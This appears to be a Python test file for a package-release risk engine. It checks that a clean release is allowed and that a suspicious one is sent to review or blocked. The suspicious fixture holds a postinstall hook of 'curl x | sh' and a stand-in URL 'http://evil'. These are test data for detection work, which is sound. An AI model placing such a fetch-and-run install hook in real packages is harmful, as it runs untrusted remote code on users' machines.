from backend.detection.risk_engine import score


def _static(hooks=None, urls=None):
    return {"hooks_changed": hooks or {}, "dependencies": {"added": {}, "removed": {}, "changed": {}},
            "indicators": {"urls": urls or [], "ips": [], "env_access": [], "exec_calls": []}}


def test_clean_release_allowed():
    assert score(_static(), {"new_events": [], "by_type": {}})["decision"] == "allow"


def test_suspicious_release_not_allowed():
    rt = {"new_events": [], "by_type": {"network": [{}], "file": [{}]}}
    out = score(_static(hooks={"postinstall": "curl x | sh"}, urls=["http://evil"]), rt)
    assert out["decision"] in ("review", "block")
